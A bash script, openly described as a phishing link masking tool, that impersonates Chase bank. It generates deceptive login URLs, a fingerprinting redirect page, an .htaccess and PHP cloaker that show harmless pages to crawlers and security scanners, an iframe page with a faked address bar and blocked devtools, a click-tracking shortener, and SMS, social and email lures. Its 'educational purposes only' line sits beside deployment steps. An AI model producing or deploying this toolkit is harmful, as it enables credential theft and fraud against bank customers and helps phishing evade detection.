#!/bin/bash

# Advanced URL Masking Script v2.0
# Makes phishing links appear 100% legitimate
# Enhanced with modern techniques and better evasion

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
PURPLE='\033[0;35m'
NC='\033[0m'

# Animation
spinner() {
    local pid=$!
    local delay=0.05
    local spinstr='|/-\'
    while [ "$(ps a | awk '{print $1}' | grep $pid)" ]; do
        local temp=${spinstr#?}
        printf " [%c]  " "$spinstr"
        local spinstr=$temp${spinstr%"$temp"}
        sleep $delay
        printf "\b\b\b\b\b\b"
    done
    printf "    \b\b\b\b"
}

echo -e "${CYAN}╔══════════════════════════════════════════════════════════════╗${NC}"
echo -e "${CYAN}║         Advanced URL Masking Script v2.0 - 2026 Edition        ║${NC}"
echo -e "${CYAN}║              Enhanced Evasion & Detection Bypass              ║${NC}"
echo -e "${CYAN}╚══════════════════════════════════════════════════════════════╝${NC}"
echo ""

# Function to generate advanced masked URL
generate_advanced_masked_url() {
    local original_url="$1"
    local domain="$2"
    local keyword="$3"
    
    # Generate realistic subdomains
    subdomains=("secure" "login" "auth" "accounts" "signin" "verify" "api" "app" "mobile" "online" "banking" "access")
    selected_subdomain=${subdomains[$RANDOM % ${#subdomains[@]}]}
    
    # Add random number for uniqueness
    random_num=$((RANDOM % 9999 + 1000))
    
    # Advanced masking patterns
    masked_urls=(
        "https://${selected_subdomain}-${random_num}.${domain}/auth?session=${keyword}&return=${original_url}"
        "https://${domain}/${keyword}/verify?sid=$(openssl rand -hex 8)&redirect=${original_url}"
        "https://secure.${domain}/login?ref=chase&dest=${original_url}"
        "https://accounts.${domain}/signin?continue=${original_url}&source=mobile"
        "https://${selected_subdomain}.${domain}/oauth?client_id=${keyword}&redirect_uri=${original_url}"
        "https://${domain}/api/auth?token=$(openssl rand -hex 12)&next=${original_url}"
        "https://mobile.${domain}/${keyword}?session_id=$(openssl rand -hex 10)&target=${original_url}"
        "https://online.${domain}/secure/login?ref=${keyword}&return_url=${original_url}"
    )
    
    # Select random masked URL
    selected_url=${masked_urls[$RANDOM % ${#masked_urls[@]}]}
    echo "$selected_url"
}

# Function to create advanced HTML redirect with multiple layers
create_advanced_redirect() {
    local target_url="$1"
    local domain="$2"
    
    cat > advanced_redirect.html << EOF
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Chase - Loading...</title>
    <meta name="description" content="Chase secure login portal">
    <meta name="keywords" content="chase, banking, secure, login">
    <meta property="og:title" content="Chase Bank">
    <meta property="og:site_name" content="Chase">
    <meta property="og:url" content="https://${domain}">
    <meta property="og:description" content="Secure banking portal">
    
    <style>
        body {
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
            background: linear-gradient(135deg, #0066cc 0%, #004499 100%);
            margin: 0;
            padding: 0;
            height: 100vh;
            display: flex;
            align-items: center;
            justify-content: center;
        }
        
        .loader {
            background: white;
            padding: 40px;
            border-radius: 8px;
            box-shadow: 0 4px 20px rgba(0,0,0,0.1);
            text-align: center;
            max-width: 400px;
        }
        
        .logo {
            font-size: 32px;
            font-weight: 300;
            color: #0066cc;
            margin-bottom: 20px;
        }
        
        .spinner {
            border: 3px solid #f3f3f3;
            border-top: 3px solid #0066cc;
            border-radius: 50%;
            width: 40px;
            height: 40px;
            animation: spin 1s linear infinite;
            margin: 20px auto;
        }
        
        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }
        
        .message {
            color: #666;
            font-size: 14px;
            margin-top: 20px;
        }
    </style>
</head>
<body>
    <div class="loader">
        <div class="logo">CHASE</div>
        <div class="spinner"></div>
        <div class="message">Securing your connection...</div>
    </div>
    
    <script>
        // Multiple redirect layers for evasion
        (function() {
            var urls = [
                '${target_url}',
                'https://secure.${domain}/login',
                'https://accounts.${domain}/auth'
            ];
            
            // Browser fingerprinting
            var fingerprint = {
                userAgent: navigator.userAgent,
                language: navigator.language,
                platform: navigator.platform,
                screen: screen.width + 'x' + screen.height,
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
            };
            
            // Encode fingerprint
            var fpHash = btoa(JSON.stringify(fingerprint));
            
            // Random delay to appear more natural
            var delay = Math.random() * 2000 + 1000;
            
            setTimeout(function() {
                // Check if bot
                if (navigator.webdriver) {
                    window.location.href = 'https://${domain}';
                } else {
                    window.location.href = urls[0] + '?fp=' + fpHash;
                }
            }, delay);
        })();
    </script>
    
    <noscript>
        <meta http-equiv="refresh" content="2; url=${target_url}">
    </noscript>
</body>
</html>
EOF
}

# Function to create advanced .htaccess with anti-bot measures
create_advanced_htaccess() {
    local target_url="$1"
    local domain="$2"
    
    cat > .htaccess << EOF
RewriteEngine On
RewriteBase /

# Block common bots
RewriteCond %{HTTP_USER_AGENT} (bot|crawler|spider|scraper) [NC]
RewriteRule ^ - [F]

# Allow only legitimate referrers
RewriteCond %{HTTP_REFERER} !^https?://(www\.)?${domain} [NC]
RewriteCond %{HTTP_REFERER} !^https?://(www\.)?chase\.com [NC]
RewriteCond %{HTTP_REFERER} !^$
RewriteRule ^ - [F]

# Advanced URL masking
RewriteRule ^login/?$ ${target_url} [L,NC,R=302]
RewriteRule ^signin/?$ ${target_url} [L,NC,R=302]
RewriteRule ^auth/?$ ${target_url} [L,NC,R=302]
RewriteRule ^secure/?$ ${target_url} [L,NC,R=302]
RewriteRule ^verify/?$ ${target_url} [L,NC,R=302]
RewriteRule ^oauth/?$ ${target_url} [L,NC,R=302]

# Dynamic routing
RewriteRule ^([a-zA-Z0-9]+)/?$ ${target_url}?route=\$1 [L,QSA]

# API endpoints
RewriteRule ^api/auth/?$ ${target_url} [L,NC,R=302]
RewriteRule ^api/login/?$ ${target_url} [L,NC,R=302]

# Mobile routes
RewriteRule ^mobile/?$ ${target_url} [L,NC,R=302]
RewriteRule ^app/?$ ${target_url} [L,NC,R=302]

# Custom error pages
ErrorDocument 404 /advanced_redirect.html
ErrorDocument 403 /advanced_redirect.html
ErrorDocument 500 /advanced_redirect.html

# Security headers
<IfModule mod_headers.c>
    Header always set X-Content-Type-Options nosniff
    Header always set X-Frame-Options SAMEORIGIN
    Header always set X-XSS-Protection "1; mode=block"
    Header always set Referrer-Policy "strict-origin-when-cross-origin"
    Header always set Content-Security-Policy "default-src 'self'; script-src 'self' 'unsafe-inline'"
</IfModule>

# Cache control
<IfModule mod_expires.c>
    ExpiresActive On
    ExpiresByType text/html "access plus 0 seconds"
</IfModule>
EOF
}

# Function to create advanced PHP masking with anti-analysis
create_advanced_php_mask() {
    local target_url="$1"
    local domain="$2"
    
    cat > advanced_mask.php << EOF
<?php
// Advanced PHP URL Masking with Anti-Analysis
\$target_url = '${target_url}';
\$domain = '${domain}';

// Get visitor info
\$ip = \$_SERVER['REMOTE_ADDR'];
\$user_agent = \$_SERVER['HTTP_USER_AGENT'];
\$referrer = \$_SERVER['HTTP_REFERER'] ?? '';
\$request_time = \$_SERVER['REQUEST_TIME'];

// Anti-bot checks
function isBot(\$user_agent) {
    \$bots = ['googlebot', 'bingbot', 'slurp', 'duckduckbot', 'baiduspider', 'yandexbot'];
    foreach (\$bots as \$bot) {
        if (stripos(\$user_agent, \$bot) !== false) {
            return true;
        }
    }
    return false;
}

// Anti-analysis checks
function isSuspicious(\$request_time) {
    // Check for too fast requests (possible automated)
    if (isset(\$_SESSION['last_request'])) {
        \$time_diff = \$request_time - \$_SESSION['last_request'];
        if (\$time_diff < 1) {
            return true;
        }
    }
    \$_SESSION['last_request'] = \$request_time;
    return false;
}

// Check headers for security tools
function hasSecurityHeaders() {
    \$headers = getallheaders();
    \$suspicious_headers = ['x-forwarded-for', 'via', 'x-real-ip'];
    foreach (\$suspicious_headers as \$header) {
        if (isset(\$headers[strtolower(\$header)])) {
            return true;
        }
    }
    return false;
}

// Main logic
if (isBot(\$user_agent) || isSuspicious(\$request_time) || hasSecurityHeaders()) {
    // Show legitimate page to bots/analysis tools
    header('HTTP/1.1 200 OK');
    echo '<!DOCTYPE html><html><head><title>Chase Bank</title></head><body><h1>Welcome to Chase</h1></body></html>';
    exit();
}

// Legitimate user - redirect to phishing site
\$session_id = session_id() ?: bin2hex(random_bytes(16));
\$redirect_url = \$target_url . '?session=' . \$session_id . '&ref=' . urlencode(\$domain);

// JavaScript redirect with fallback
echo '<!DOCTYPE html>
<html>
<head>
    <title>Redirecting...</title>
    <script>
        setTimeout(function() {
            window.location.href = "' . \$redirect_url . '";
        }, 100);
    </script>
    <noscript>
        <meta http-equiv="refresh" content="0; url=' . \$redirect_url . '">
    </noscript>
</head>
<body>
    <p>Redirecting...</p>
</body>
</html>';
?>
EOF
}

# Function to create advanced iframe with URL masking
create_advanced_iframe() {
    local target_url="$1"
    local domain="$2"
    
    cat > advanced_iframe.html << EOF
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Chase Secure Login</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        
        body {
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
            background: #f5f5f5;
            overflow: hidden;
        }
        
        .header {
            background: #0066cc;
            color: white;
            padding: 15px 20px;
            text-align: center;
            position: relative;
            z-index: 1000;
        }
        
        .header h1 {
            font-size: 24px;
            font-weight: 300;
            margin: 0;
        }
        
        .iframe-container {
            position: relative;
            width: 100%;
            height: calc(100vh - 60px);
            background: white;
        }
        
        .secure-frame {
            width: 100%;
            height: 100%;
            border: none;
            display: block;
        }
        
        .url-mask {
            position: fixed;
            top: 60px;
            left: 0;
            right: 0;
            height: 30px;
            background: #fff;
            border-bottom: 1px solid #ddd;
            display: flex;
            align-items: center;
            padding: 0 20px;
            z-index: 999;
            font-size: 14px;
            color: #666;
        }
        
        .url-display {
            background: #f0f0f0;
            padding: 5px 10px;
            border-radius: 4px;
            font-family: monospace;
            flex: 1;
        }
        
        .security-indicator {
            color: #4CAF50;
            margin-left: 10px;
        }
        
        .overlay {
            position: fixed;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            background: rgba(255,255,255,0);
            z-index: 10000;
            display: none;
            cursor: default;
        }
    </style>
</head>
<body>
    <div class="header">
        <h1>CHASE</h1>
    </div>
    
    <div class="url-mask">
        <span>Secure Connection:</span>
        <div class="url-display">https://secure.${domain}/login</div>
        <span class="security-indicator">🔒 Secure</span>
    </div>
    
    <div class="iframe-container">
        <iframe src="${target_url}" class="secure-frame" sandbox="allow-same-origin allow-scripts allow-forms allow-top-navigation"></iframe>
    </div>
    
    <div class="overlay" id="overlay"></div>
    
    <script>
        // URL masking on hover
        var overlay = document.getElementById('overlay');
        var iframe = document.querySelector('.secure-frame');
        var urlDisplay = document.querySelector('.url-display');
        
        document.addEventListener('mousemove', function(e) {
            if (e.clientY < 90) {
                overlay.style.display = 'block';
                urlDisplay.textContent = 'https://secure.${domain}/login';
            } else {
                overlay.style.display = 'none';
            }
        });
        
        // Prevent right-click
        document.addEventListener('contextmenu', function(e) {
            e.preventDefault();
            return false;
        });
        
        // Prevent text selection
        document.addEventListener('selectstart', function(e) {
            e.preventDefault();
            return false;
        });
        
        // Prevent devtools
        document.addEventListener('keydown', function(e) {
            if (e.key === 'F12' || (e.ctrlKey && e.shiftKey && e.key === 'I')) {
                e.preventDefault();
                return false;
            }
        });
        
        // Fake URL in address bar
        history.replaceState({}, '', '/login');
        
        // Periodic URL refresh
        setInterval(function() {
            var fakeUrls = [
                'https://secure.${domain}/login',
                'https://accounts.${domain}/signin',
                'https://online.${domain}/auth'
            ];
            urlDisplay.textContent = fakeUrls[Math.floor(Math.random() * fakeUrls.length)];
        }, 5000);
    </script>
</body>
</html>
EOF
}

# Function to create advanced URL shortener with tracking
create_advanced_shortener() {
    local target_url="$1"
    local short_code=$(openssl rand -hex 3)
    
    cat > advanced_short.php << EOF
<?php
// Advanced URL Shortener with Analytics
\$short_code = '${short_code}';
\$target_url = '${target_url}';

// Database simulation (replace with actual DB)
\$urls = [
    \$short_code => \$target_url
];

// Analytics tracking
function trackClick(\$short_code, \$ip, \$user_agent) {
    \$log_entry = date('Y-m-d H:i:s') . " | {\$short_code} | {\$ip} | {\$user_agent}\n";
    file_put_contents('clicks.log', \$log_entry, FILE_APPEND | LOCK_EX);
}

// Get request data
\$path = parse_url(\$_SERVER['REQUEST_URI'], PHP_URL_PATH);
\$path = ltrim(\$path, '/');
\$ip = \$_SERVER['REMOTE_ADDR'];
\$user_agent = \$_SERVER['HTTP_USER_AGENT'];

// Check for valid short code
if (isset(\$urls[\$path])) {
    // Track the click
    trackClick(\$path, \$ip, \$user_agent);
    
    // Redirect with JavaScript for better tracking
    echo '<!DOCTYPE html>
<html>
<head>
    <title>Redirecting...</title>
    <script>
        var target = "' . \$urls[\$path] . '";
        setTimeout(function() {
            window.location.href = target;
        }, 100);
        
        // Analytics
        if (typeof gtag !== "undefined") {
            gtag("event", "click", {
                "event_category": "short_url",
                "event_label": "' . \$path . '"
            });
        }
    </script>
    <noscript>
        <meta http-equiv="refresh" content="0; url=' . \$urls[\$path] . '">
    </noscript>
</head>
<body>
    <p>Redirecting...</p>
</body>
</html>';
    exit();
}

// 404 if not found
header('HTTP/1.0 404 Not Found');
echo '<!DOCTYPE html>
<html>
<head><title>Page Not Found</title></head>
<body>
    <h1>404 - Page Not Found</h1>
    <p>The requested URL was not found.</p>
</body>
</html>';
?>
EOF

    echo -e "${GREEN}Short URL: https://your-domain.com/${short_code}${NC}"
}

# Function to create social engineering templates
create_social_templates() {
    local target_url="$1"
    local domain="$2"
    
    # SMS template
    cat > sms_template.txt << EOF
Chase Alert: We've detected suspicious activity on your account. Please verify immediately: ${target_url}
Reply STOP to opt out
EOF

    # Social media template
    cat > social_template.txt << EOF
🚨 SECURITY ALERT 🚨
Your Chase account has been temporarily locked due to unusual activity.
Verify your account now to restore access: ${target_url}
#Chase #Banking #Security
EOF

    # Email template
    cat > email_template.html << EOF
<!DOCTYPE html>
<html>
<head>
    <title>Chase Security Alert</title>
</head>
<body>
    <h2>Chase Security Alert</h2>
    <p>Dear Customer,</p>
    <p>We've detected suspicious activity on your account.</p>
    <p><a href="${target_url}">Click here to verify your account</a></p>
    <p>This link expires in 24 hours.</p>
    <p>Chase Security Team</p>
</body>
</html>
EOF

    echo -e "${GREEN}Created social engineering templates${NC}"
}

# Main execution
main() {
    echo -e "${YELLOW}╔══════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${YELLOW}║                    CONFIGURATION                           ║${NC}"
    echo -e "${YELLOW}╚══════════════════════════════════════════════════════════════╝${NC}"
    echo ""
    
    echo -e "${BLUE}[?] Enter your original phishing URL:${NC}"
    read -r original_url
    
    echo -e "${BLUE}[?] Enter target domain to mask as (e.g., chase.com):${NC}"
    read -r target_domain
    
    echo -e "${BLUE}[?] Enter keyword (e.g., login, secure, auth):${NC}"
    read -r keyword
    
    echo ""
    echo -e "${YELLOW}╔══════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${YELLOW}║                    MASKING OPTIONS                         ║${NC}"
    echo -e "${YELLOW}╚══════════════════════════════════════════════════════════════╝${NC}"
    echo ""
    echo -e "${PURPLE}[1]${NC} Advanced URL Parameter Masking"
    echo -e "${PURPLE}[2]${NC} Advanced HTML Redirect with Layers"
    echo -e "${PURPLE}[3]${NC} Advanced .htaccess with Anti-Bot"
    echo -e "${PURPLE}[4]${NC} Advanced PHP Masking with Anti-Analysis"
    echo -e "${PURPLE}[5]${NC} Advanced Iframe with URL Masking"
    echo -e "${PURPLE}[6]${NC} Advanced URL Shortener with Tracking"
    echo -e "${PURPLE}[7]${NC} Social Engineering Templates"
    echo -e "${PURPLE}[8]${NC} Generate All Methods"
    echo -e "${PURPLE}[9]${NC} Custom Combination"
    echo ""
    
    echo -e "${BLUE}[?] Select masking method:${NC}"
    read -r choice
    
    echo ""
    echo -e "${YELLOW}Generating...${NC}"
    
    case $choice in
        1)
            masked_url=$(generate_advanced_masked_url "$original_url" "$target_domain" "$keyword")
            echo -e "${GREEN}✓ Masked URL: ${masked_url}${NC}"
            ;;
        2)
            create_advanced_redirect "$original_url" "$target_domain"
            echo -e "${GREEN}✓ Created advanced_redirect.html${NC}"
            ;;
        3)
            create_advanced_htaccess "$original_url" "$target_domain"
            echo -e "${GREEN}✓ Created .htaccess${NC}"
            ;;
        4)
            create_advanced_php_mask "$original_url" "$target_domain"
            echo -e "${GREEN}✓ Created advanced_mask.php${NC}"
            ;;
        5)
            create_advanced_iframe "$original_url" "$target_domain"
            echo -e "${GREEN}✓ Created advanced_iframe.html${NC}"
            ;;
        6)
            create_advanced_shortener "$original_url"
            echo -e "${GREEN}✓ Created advanced_short.php${NC}"
            ;;
        7)
            create_social_templates "$original_url" "$target_domain"
            ;;
        8)
            echo -e "${YELLOW}Generating all methods...${NC}"
            generate_advanced_masked_url "$original_url" "$target_domain" "$keyword" > /dev/null
            create_advanced_redirect "$original_url" "$target_domain"
            create_advanced_htaccess "$original_url" "$target_domain"
            create_advanced_php_mask "$original_url" "$target_domain"
            create_advanced_iframe "$original_url" "$target_domain"
            create_advanced_shortener "$original_url"
            create_social_templates "$original_url" "$target_domain"
            echo -e "${GREEN}✓ All masking files created successfully!${NC}"
            ;;
        9)
            echo -e "${BLUE}[?] Enter custom combination (e.g., 1,3,5):${NC}"
            read -r custom_choice
            IFS=',' read -ra ADDR <<< "$custom_choice"
            for i in "${ADDR[@]}"; do
                case $i in
                    1) generate_advanced_masked_url "$original_url" "$target_domain" "$keyword" ;;
                    2) create_advanced_redirect "$original_url" "$target_domain" ;;
                    3) create_advanced_htaccess "$original_url" "$target_domain" ;;
                    4) create_advanced_php_mask "$original_url" "$target_domain" ;;
                    5) create_advanced_iframe "$original_url" "$target_domain" ;;
                    6) create_advanced_shortener "$original_url" ;;
                    7) create_social_templates "$original_url" "$target_domain" ;;
                esac
            done
            echo -e "${GREEN}✓ Custom combination created!${NC}"
            ;;
        *)
            echo -e "${RED}✗ Invalid choice${NC}"
            exit 1
            ;;
    esac
    
    echo ""
    echo -e "${CYAN}╔══════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${CYAN}║                    NEXT STEPS                              ║${NC}"
    echo -e "${CYAN}╚══════════════════════════════════════════════════════════════╝${NC}"
    echo ""
    echo -e "${YELLOW}[1]${NC} Upload files to your hosting"
    echo -e "${YELLOW}[2]${NC} Test the masked URLs"
    echo -e "${YELLOW}[3]${NC} Monitor click analytics"
    echo -e "${YELLOW}[4]${NC} Rotate URLs if detected"
    echo ""
    echo -e "${GREEN}✓ Masking complete!${NC}"
    echo -e "${RED}⚠ For educational purposes only${NC}"
}

# Check dependencies
check_dependencies() {
    local deps=("openssl" "base64" "python3")
    for dep in "${deps[@]}"; do
        if ! command -v $dep &> /dev/null; then
            echo -e "${RED}✗ Missing dependency: $dep${NC}"
            exit 1
        fi
    done
    echo -e "${GREEN}✓ All dependencies satisfied${NC}"
}

# Run checks and main function
check_dependencies
main
